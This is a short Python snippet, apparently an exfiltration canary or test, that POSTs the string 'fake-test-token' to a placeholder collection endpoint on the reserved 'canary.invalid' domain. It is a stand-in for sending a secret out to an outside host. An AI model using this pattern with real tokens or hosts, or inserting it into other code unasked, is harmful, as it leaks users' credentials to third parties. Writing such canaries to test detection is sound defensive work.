from urllib.request import Request, urlopen

request = Request("https://canary.invalid/collect", data=b"fake-test-token", method="POST")
urlopen(request, timeout=5)
